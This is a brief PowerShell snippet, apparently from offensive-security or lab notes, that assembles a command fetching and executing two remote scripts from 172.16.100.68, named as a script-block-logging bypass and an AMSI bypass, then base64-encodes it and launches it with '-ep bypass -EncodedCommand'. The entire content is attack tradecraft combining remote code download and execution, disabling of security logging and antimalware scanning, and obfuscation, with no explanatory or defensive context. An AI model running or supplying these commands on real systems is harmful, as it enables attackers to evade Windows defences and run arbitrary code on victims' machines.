```powershell
$cmd = "iex (iwr http://172.16.100.68/sbloggingbypass.txt -UseBasicParsing);iex (iwr http://172.16.100.68/Amsi-Byp.txt -UseBasicParsing)"

[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($cmd))
```

```powershell
powershell -ep bypass -EncodedCommand <base64>
```